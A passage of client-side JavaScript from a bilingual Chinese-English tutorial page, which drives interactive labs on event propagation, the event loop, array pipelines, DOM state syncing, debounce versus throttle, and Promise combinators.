              logBox.scrollTop = logBox.scrollHeight;
            }
            if (idx === steps.length - 1 && summaryBox) {
              if (stopAtTarget && targetKey !== 'grandparent') {
                summaryBox.textContent = isEn
                  ? '⛔ Propagation stopped at ' + nodeLabel(targetKey) + '! Bubbling halted — div#grandparent delegated listener NEVER fired.'
                  : '⛔ 事件於 ' + nodeLabel(targetKey) + ' 呼叫 stopPropagation() 中斷！冒泡停止，div#grandparent 的事件委派監聽器完全未被觸發。';
              } else if (targetKey === 'button') {
                summaryBox.textContent = isEn
                  ? '✅ Full lifecycle complete! Event bubbled to div#grandparent where event.target.closest("button") matched #child-btn.'
                  : '✅ 完整傳播結束！事件冒泡回 div#grandparent，成功透過 event.target.closest("button") 命中 #child-btn 完成事件委派。';
              } else {
                summaryBox.textContent = isEn
                  ? 'ℹ️ Clicked ' + nodeLabel(targetKey) + '. Delegated listener checked closest("button") and safely ignored non-button clicks.'
                  : 'ℹ️ 點擊目標為 ' + nodeLabel(targetKey) + '。事件委派檢查 closest("button") 回傳 null，安全略過非按鈕點擊。';
              }
            }
          }, idx * 320);
          evTimers.push(timer);
        });
      }

      if (capBtn) {
        capBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          useCapture = !useCapture;
          updateEvButtons();
        });
      }
      if (stopBtn) {
        stopBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          stopAtTarget = !stopAtTarget;
          updateEvButtons();
        });
      }
      if (resetBtn) {
        resetBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          clearEvTimers();
          clearRings();
          if (logBox) logBox.textContent = isEn ? '// Click any nested box on the left to trace...' : '// 點擊左側任一嵌套層級開始追蹤事件傳播...';
          if (summaryBox) summaryBox.textContent = isEn ? 'Ready. Toggle Capture or stopPropagation() above, then click #child-btn.' : '已重置。可切換上方 Capture 與 stopPropagation() 選項後點擊左側按鈕。';
        });
      }
      if (childTrigger) {
        childTrigger.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('button');
        });
      }
      if (rings.button) {
        rings.button.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('button');
        });
      }
      if (rings.parent) {
        rings.parent.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('parent');
        });
      }
      if (rings.grandparent) {
        rings.grandparent.addEventListener('click', function(e) {
          e.stopPropagation();
          runPropagation('grandparent');
        });
      }
      updateEvButtons();
    }

    /* --- Lab C: Event Loop Step-Through Visualizer --- */
    var elStage = document.getElementById('ch04-loop-lab');
    if (elStage && !elStage.dataset.labInit) {
      elStage.dataset.labInit = 'true';
      var stepIdx = 0;
      var autoTimer = null;

      var stepBtn = elStage.querySelector('[data-el-action="step"]');
      var autoBtn = elStage.querySelector('[data-el-action="auto"]');
      var elResetBtn = elStage.querySelector('[data-el-action="reset"]');
      var badgeEl = elStage.querySelector('[data-el-step-badge]');
      var codeLines = elStage.querySelectorAll('[data-el-line]');
      var stackBox = elStage.querySelector('[data-el-stack]');
      var microBox = elStage.querySelector('[data-el-micro]');
      var macroBox = elStage.querySelector('[data-el-macro]');
      var consoleBox = elStage.querySelector('[data-el-console]');
      var explainBox = elStage.querySelector('[data-el-explain]');

      var STEPS = [
        {
          line: 0,
          stack: ['main()'],
          micro: [],
          macro: [],
          output: [],
          tw: '準備執行全域腳本 main()。點擊「▶ 下一步」觀察 Call Stack、Microtask 與 Macrotask 的即時排程。',
          en: 'Global script main() is loaded on the Call Stack. Click "▶ Next Step" to trace Stack, Microtask, and Macrotask scheduling.'
        },
        {
          line: 1,
          stack: ['main()', "log('1: sync start')"],
          micro: [],
          macro: [],
          output: ['1: sync start'],
          tw: 'Line 1：同步 console.log() 進入 Call Stack 立即執行，印出 "1: sync start" 後彈出堆疊。',
          en: 'Line 1: Synchronous console.log() pushes onto the Call Stack, prints "1: sync start", and pops immediately.'
        },
        {
          line: 2,
          stack: ['main()', 'setTimeout(cb, 0)'],
          micro: [],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start'],
          tw: 'Line 2：setTimeout 交由 Web APIs 計時（0ms 到期），回呼排入 Macrotask Queue 等待，不立即執行。',
          en: 'Line 2: setTimeout delegates to Web APIs (0ms timer expires), enqueueing its callback in the Macrotask Queue.'
        },
        {
          line: 3,
          stack: ['main()', 'Promise.resolve().then(cb)'],
          micro: ["cb: log('3: microtask')"],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start'],
          tw: 'Line 3：已決議的 Promise.then() 將回呼排入高優先權 Microtask Queue（排程順位高於 Macrotask）。',
          en: 'Line 3: Settled Promise.then() queues its reaction callback into the high-priority Microtask Queue.'
        },
        {
          line: 4,
          stack: ['main()', "log('4: sync end')"],
          micro: ["cb: log('3: microtask')"],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start', '4: sync end'],
          tw: 'Line 4：主執行緒必須先跑完所有同步程式碼！印出 "4: sync end"，兩個非同步回呼仍在佇列等待。',
          en: 'Line 4: Synchronous code runs to completion first! Prints "4: sync end" while both async callbacks stay queued.'
        },
        {
          line: 5,
          stack: [],
          micro: ["cb: log('3: microtask')"],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start', '4: sync end'],
          tw: 'Call Stack 清空！Event Loop 規則強制「先清空整個 Microtask Queue」，即使 setTimeout(0) 更早註冊。',
          en: 'Call Stack is empty! The Event Loop MUST drain the entire Microtask Queue before taking any Macrotask.'
        },
        {
          line: 3,
          stack: ['Promise cb', "log('3: microtask')"],
          micro: [],
          macro: ["cb: log('2: macrotask')"],
          output: ['1: sync start', '4: sync end', '3: microtask'],
          tw: '執行 Microtask：取出 Promise 回呼推入 Call Stack 執行，印出 "3: microtask"，微任務佇列全數清空！',
          en: 'Microtask runs: Promise callback executes on the Call Stack, printing "3: microtask". Microtask Queue is now empty!'
        },
        {
          line: 2,
          stack: ['Timer cb', "log('2: macrotask')"],
          micro: [],
          macro: [],
          output: ['1: sync start', '4: sync end', '3: microtask', '2: macrotask'],
          tw: '執行 Macrotask：Microtask 清空後，Event Loop 才取出 setTimeout 回呼執行，印出 "2: macrotask"。',
          en: 'Macrotask runs: Only after microtasks drain does the Event Loop dequeue setTimeout, printing "2: macrotask".'
        },
        {
          line: 5,
          stack: [],
          micro: [],
          macro: [],
          output: ['1: sync start', '4: sync end', '3: microtask', '2: macrotask'],
          tw: '🏁 完成！最終輸出必為 1 ➔ 4 ➔ 3 ➔ 2。核心結論：Sync > Microtask (Promise) > Macrotask (setTimeout)。',
          en: '🏁 Complete! Guaranteed order: 1 ➔ 4 ➔ 3 ➔ 2. Priority: Sync > Microtask (Promise) > Macrotask (setTimeout).'
        }
      ];

      function renderChips(box, items, extraCls) {
        if (!box) return;
        if (!items.length) {
          var empty = document.createElement('span');
          empty.style.cssText = 'font-size:12.5px;color:#94a3b8;';
          empty.textContent = isEn ? '(empty)' : '(空)';
          box.replaceChildren(empty);
          return;
        }
        var chips = items.map(function(txt) {
          var sp = document.createElement('span');
          sp.className = 'el-chip' + (extraCls ? ' ' + extraCls : '');
          sp.textContent = txt;
          return sp;
        });
        box.replaceChildren.apply(box, chips);
      }

      function stopAuto() {
        if (autoTimer) {
          clearInterval(autoTimer);
          autoTimer = null;
        }
        if (autoBtn) {
          autoBtn.classList.remove('is-active');
          autoBtn.textContent = isEn ? '⏩ Auto Play' : '⏩ 自動播放 (Auto)';
        }
      }

      function renderStep(idx) {
        stepIdx = idx;
        var s = STEPS[idx];
        if (badgeEl) badgeEl.textContent = 'Step ' + idx + ' / ' + (STEPS.length - 1);
        codeLines.forEach(function(ln) {
          ln.classList.toggle('is-current', Number(ln.dataset.elLine) === s.line);
        });
        renderChips(stackBox, s.stack, '');
        renderChips(microBox, s.micro, 'is-micro');
        renderChips(macroBox, s.macro, 'is-macro');
        if (consoleBox) {
          consoleBox.textContent = s.output.length
            ? s.output.map(function(o) { return '> ' + o; }).join('\n')
            : (isEn ? '// (no output yet)' : '// (尚無輸出)');
        }
        if (explainBox) {
          explainBox.textContent = isEn ? s.en : s.tw;
        }
      }

      if (stepBtn) {
        stepBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          stopAuto();
          renderStep(stepIdx < STEPS.length - 1 ? stepIdx + 1 : 0);
        });
      }
      if (autoBtn) {
        autoBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          if (autoTimer) {
            stopAuto();
            return;
          }
          if (stepIdx >= STEPS.length - 1) renderStep(0);
          autoBtn.classList.add('is-active');
          autoBtn.textContent = isEn ? '⏸ Pause' : '⏸ 暫停播放';
          autoTimer = setInterval(function() {
            if (stepIdx < STEPS.length - 1) {
              renderStep(stepIdx + 1);
            } else {
              stopAuto();
            }
          }, 1150);
        });
      }
      if (elResetBtn) {
        elResetBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          stopAuto();
          renderStep(0);
        });
      }
      renderStep(0);
    }

    /* --- Lab D: Functional Array Pipeline (filter -> map -> reduce) --- */
    var pipeStage = document.getElementById('ch04-pipe-lab');
    if (pipeStage && !pipeStage.dataset.labInit) {
      pipeStage.dataset.labInit = 'true';
      var PIPE_DATA = [
        { id: 'T1', title: 'ES6+ Scope', status: 'done', score: 90 },
        { id: 'T2', title: 'XSS Guard', status: 'todo', score: 80 },
        { id: 'T3', title: 'Delegation', status: 'done', score: 95 },
        { id: 'T4', title: 'Event Loop', status: 'todo', score: 85 }
      ];
      var pipeFilter = 'all';
      var pipeBonus = 10;
      var pipeSrc = pipeStage.querySelector('[data-pipe-src]');
      var pipeFilteredBox = pipeStage.querySelector('[data-pipe-filtered]');
      var pipeMappedBox = pipeStage.querySelector('[data-pipe-mapped]');
      var pipeCount = pipeStage.querySelector('[data-pipe-count]');
      var pipeSum = pipeStage.querySelector('[data-pipe-sum]');
      var pipeCode = pipeStage.querySelector('[data-pipe-code]');
      var fBtns = pipeStage.querySelectorAll('[data-pipe-filter]');
      var bBtns = pipeStage.querySelectorAll('[data-pipe-bonus]');

      function renderPipe() {
        if (pipeSrc) {
          pipeSrc.textContent = JSON.stringify(PIPE_DATA.map(function(x) { return x.id + ':' + x.status + '(' + x.score + ')'; }));
        }
        var filtered = PIPE_DATA.filter(function(t) { return pipeFilter === 'all' || t.status === pipeFilter; });
        var mapped = filtered.map(function(t) { return t.score + pipeBonus; });
        var total = mapped.reduce(function(acc, s) { return acc + s; }, 0);

        fBtns.forEach(function(b) { b.classList.toggle('is-active', b.dataset.pipeFilter === pipeFilter); });
        bBtns.forEach(function(b) { b.classList.toggle('is-active', Number(b.dataset.pipeBonus) === pipeBonus); });

        if (pipeFilteredBox) {
          var fChips = filtered.map(function(t) {
            var sp = document.createElement('span');
            sp.className = 'el-chip';
            sp.textContent = t.id + ' (' + t.status + ': ' + t.score + ')';
            return sp;
          });
          pipeFilteredBox.replaceChildren.apply(pipeFilteredBox, fChips);
        }
        if (pipeMappedBox) {
          var mChips = mapped.map(function(v, i) {
            var sp = document.createElement('span');
            sp.className = 'el-chip is-micro';
            sp.textContent = filtered[i].id + ' ➔ ' + v;
            return sp;
          });
          pipeMappedBox.replaceChildren.apply(pipeMappedBox, mChips);
        }
        if (pipeCount) pipeCount.textContent = (isEn ? 'Matched: ' : '命中 ') + filtered.length + (isEn ? ' items' : ' 筆');
        if (pipeSum) pipeSum.textContent = 'reduce sum = ' + total;
        if (pipeCode) {
          pipeCode.textContent =
            'const total = tasks\n' +
            '  .filter(t => ' + (pipeFilter === 'all' ? 'true' : "t.status === '" + pipeFilter + "'") + ') // -> ' + filtered.length + ' items\n' +
            '  .map(t => t.score + ' + pipeBonus + ')       // -> [' + mapped.join(', ') + ']\n' +
            '  .reduce((acc, s) => acc + s, 0); // -> ' + total;
        }
      }
      fBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); pipeFilter = btn.dataset.pipeFilter; renderPipe(); });
      });
      bBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); pipeBonus = Number(btn.dataset.pipeBonus); renderPipe(); });
      });
      renderPipe();
    }

    /* --- Lab E: dataset + classList + --progress Live Sync --- */
    var domStage = document.getElementById('ch04-dom-lab');
    if (domStage && !domStage.dataset.labInit) {
      domStage.dataset.labInit = 'true';
      var domStatus = 'todo';
      var domRate = 65;
      var domBtns = domStage.querySelectorAll('[data-dom-status]');
      var domSlider = document.getElementById('dom-sl-rate');
      var domVal = document.getElementById('dom-val-rate');
      var liveCard = document.getElementById('dom-live-card');
      var livePill = document.getElementById('dom-live-pill');
      var liveFill = document.getElementById('dom-live-fill');
      var liveCap = document.getElementById('dom-live-caption');
      var domConsole = document.getElementById('dom-lab-console');

      function renderDomLab() {
        domBtns.forEach(function(b) { b.classList.toggle('is-active', b.dataset.domStatus === domStatus); });
        if (domVal) domVal.textContent = domRate + '%';
        if (liveCard) {
          liveCard.dataset.status = domStatus;
          liveCard.style.borderColor = domStatus === 'done' ? '#0d9488' : (domStatus === 'active' ? '#0284c7' : '#94a3b8');
          liveCard.style.background = domStatus === 'done' ? '#f0fdfa' : (domStatus === 'active' ? '#eff6ff' : '#ffffff');
        }
        if (livePill) {
          livePill.className = 'web-lab-badge' + (domStatus === 'active' ? ' is-warn' : '');
          livePill.textContent = domStatus === 'done'
            ? (isEn ? 'done ✅ Completed' : 'done ✅ 已完成')
            : (domStatus === 'active' ? (isEn ? 'active ⚡ In Progress' : 'active ⚡ 進行中') : (isEn ? 'todo 📝 Pending' : 'todo 📝 待辦中'));
        }
        if (liveFill) liveFill.style.width = domRate + '%';
        if (liveCap) liveCap.textContent = (isEn ? "Width driven by style.setProperty('--progress', '" : "目前寬度由 style.setProperty('--progress', '") + domRate + "%')";
        if (domConsole) {
          domConsole.textContent =
            "card.dataset.status = '" + domStatus + "';\n" +
            "card.classList.toggle('is-done', " + (domStatus === 'done') + ");\n" +
            "fill.style.setProperty('--progress', '" + domRate + "%');";
        }
      }
      domBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); domStatus = btn.dataset.domStatus; renderDomLab(); });
      });
      if (domSlider) {
        ['click', 'mousedown', 'keydown'].forEach(function(ev) { domSlider.addEventListener(ev, function(e) { e.stopPropagation(); }); });
        domSlider.addEventListener('input', function() { domRate = Number(domSlider.value); renderDomLab(); });
      }
      renderDomLab();
    }

    /* --- Lab F: Debounce vs Throttle Timing Simulator --- */
    var dbStage = document.getElementById('ch04-debounce-lab');
    if (dbStage && !dbStage.dataset.labInit) {
      dbStage.dataset.labInit = 'true';
      var rawN = 0, thrN = 0, debN = 0, lastThr = 0, debTimer = null, burstTimer = null;
      var fireBtn = document.getElementById('db-fire-btn');
      var burstBtn = document.getElementById('db-burst-btn');
      var resetBtn = document.getElementById('db-reset-btn');
      var cntRaw = document.getElementById('db-cnt-raw');
      var cntThr = document.getElementById('db-cnt-thr');
      var cntDeb = document.getElementById('db-cnt-deb');
      var laneRaw = document.getElementById('db-lane-raw');
      var laneThr = document.getElementById('db-lane-thr');
      var laneDeb = document.getElementById('db-lane-deb');

      function pushDot(lane, label, cls) {
        if (!lane) return;
        if (lane.children.length >= 10) lane.removeChild(lane.firstChild);
        var sp = document.createElement('span');
        sp.className = 'el-chip' + (cls ? ' ' + cls : '');
        sp.textContent = label;
        lane.appendChild(sp);
      }
      function updateDbLabels() {
        var unit = isEn ? ' calls' : ' 次';
        if (cntRaw) cntRaw.textContent = rawN + unit;
        if (cntThr) cntThr.textContent = thrN + unit;
        if (cntDeb) cntDeb.textContent = debN + unit;
      }
      function fireOnce() {
        var now = Date.now();
        rawN++;
        pushDot(laneRaw, '#' + rawN, 'is-macro');
        if (now - lastThr >= 400) {
          lastThr = now;
          thrN++;
          pushDot(laneThr, 'T#' + thrN, 'is-micro');
        }
        if (debTimer) clearTimeout(debTimer);
        debTimer = setTimeout(function() {
          debN++;
          pushDot(laneDeb, 'D#' + debN, '');
          updateDbLabels();
        }, 500);
        updateDbLabels();
      }
      if (fireBtn) fireBtn.addEventListener('click', function(e) { e.stopPropagation(); fireOnce(); });
      if (burstBtn) {
        burstBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          if (burstTimer) clearInterval(burstTimer);
          var left = 8;
          fireOnce();
          left--;
          burstTimer = setInterval(function() {
            if (left <= 0) { clearInterval(burstTimer); burstTimer = null; return; }
            fireOnce();
            left--;
          }, 90);
        });
      }
      if (resetBtn) {
        resetBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          if (burstTimer) { clearInterval(burstTimer); burstTimer = null; }
          if (debTimer) { clearTimeout(debTimer); debTimer = null; }
          rawN = 0; thrN = 0; debN = 0; lastThr = 0;
          [laneRaw, laneThr, laneDeb].forEach(function(ln) { if (ln) ln.replaceChildren(); });
          updateDbLabels();
        });
      }
      updateDbLabels();
    }

    /* --- Lab G: Promise Combinators Simulator --- */
    var asyncStage = document.getElementById('ch04-async-lab');
    if (asyncStage && !asyncStage.dataset.labInit) {
      asyncStage.dataset.labInit = 'true';
      var asyncMode = 'all';
      var injectFail = false;
      var aBtns = asyncStage.querySelectorAll('[data-async-mode]');
      var failBtn = document.getElementById('async-fail-toggle');
      var stBadge = document.getElementById('async-status-badge');
      var tmBadge = document.getElementById('async-time-badge');
      var aConsole = document.getElementById('async-lab-console');
      var aExplain = document.getElementById('async-lab-explain');

      function renderAsyncLab() {
        aBtns.forEach(function(b) { b.classList.toggle('is-active', b.dataset.asyncMode === asyncMode); });
        if (failBtn) {
          failBtn.classList.toggle('is-active', injectFail);
          failBtn.textContent = injectFail
            ? (isEn ? '💥 API #2 Injecting 500 Error' : '💥 API #2 模擬：500 錯誤')
            : (isEn ? '✅ API #2 Healthy (200 OK)' : '✅ API #2 模擬：正常 200 OK');
        }
        var ok = true, time = 400, out = '', exp = '';
        if (asyncMode === 'all') {
          if (!injectFail) {
            out = "Promise.all([api1(300ms), api2(400ms), api3(250ms)])\n➔ Fulfilled: [tasks, stats, tips]";
            exp = isEn ? 'All 3 succeeded! Resolves at max(300,400,250) = 400ms.' : '三支 API 全數成功！僅等最慢的一支，總耗時 400ms。';
          } else {
            ok = false; time = 400;
            out = "Promise.all([api1(300ms), api2_FAIL(400ms), api3(250ms)])\n➔ ❌ REJECTED immediately at 400ms (Fail-Fast): Error('500')";
            exp = isEn ? 'Fail-Fast! One rejection rejects the entire Promise.all() result.' : 'Fail-Fast 機制！API #2 一失敗整包立刻 Reject，連同成功的結果也拿不到。';
          }
        } else if (asyncMode === 'allSettled') {
          time = 400;
          if (!injectFail) {
            out = "Promise.allSettled([...]) ➔ All 3 { status: 'fulfilled', value }";
            exp = isEn ? 'Never rejects; waits for all 3 and reports each status cleanly.' : '等待全部落定，三張儀表板卡片皆回報 fulfilled。';
          } else {
            out = "[\n  { status: 'fulfilled', value: tasks },\n  { status: 'rejected',  reason: '500' },\n  { status: 'fulfilled', value: tips }\n]";
            exp = isEn ? 'Fault-tolerant! API #2 failed, yet UI still renders tasks & tips.' : '容錯首選！即使 API #2 失敗，仍保留其餘 2 筆成功資料局部渲染。';
          }
        } else if (asyncMode === 'race') {
          time = 250;
          out = "Promise.race([api1(300ms), api2(400ms), api3(250ms)])\n➔ Settled at 250ms with API #3 result (tips)!";
          exp = isEn ? 'First settled wins (250ms); note if the fastest one rejects, race rejects.' : '最快落定者勝出 (250ms)：常用於搭配 AbortSignal.timeout 實作超時競速。';
        } else {
          time = 250;
          out = "Promise.any([api1(300ms), api2(400ms), api3(250ms)])\n➔ Fulfilled at 250ms with first SUCCESS (API #3)!";
          exp = isEn ? 'First fulfilled wins and ignores individual rejections unless ALL fail.' : '忽略單一失敗，只取最快成功回傳者（多節點備援首選）。';
        }
        if (stBadge) {
          stBadge.className = 'web-lab-badge' + (ok ? '' : ' is-danger');
          stBadge.textContent = ok ? (isEn ? '✅ Fulfilled / Settled' : '✅ 成功 / 落定回傳') : (isEn ? '❌ Rejected (Fail-Fast)' : '❌ 整批失敗 Rejected');
        }
        if (tmBadge) tmBadge.textContent = (isEn ? 'Total Time: ' : '總耗時：') + time + 'ms';
        if (aConsole) aConsole.textContent = out;
        if (aExplain) aExplain.textContent = exp;
      }
      aBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); asyncMode = btn.dataset.asyncMode; renderAsyncLab(); });
      });
      if (failBtn) {
        failBtn.addEventListener('click', function(e) { e.stopPropagation(); injectFail = !injectFail; renderAsyncLab(); });
      }
      renderAsyncLab();
    }
  }
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', initWebSlides);
  } else {
    initWebSlides();
  }
  setTimeout(initWebSlides, 400);
})();
</script>
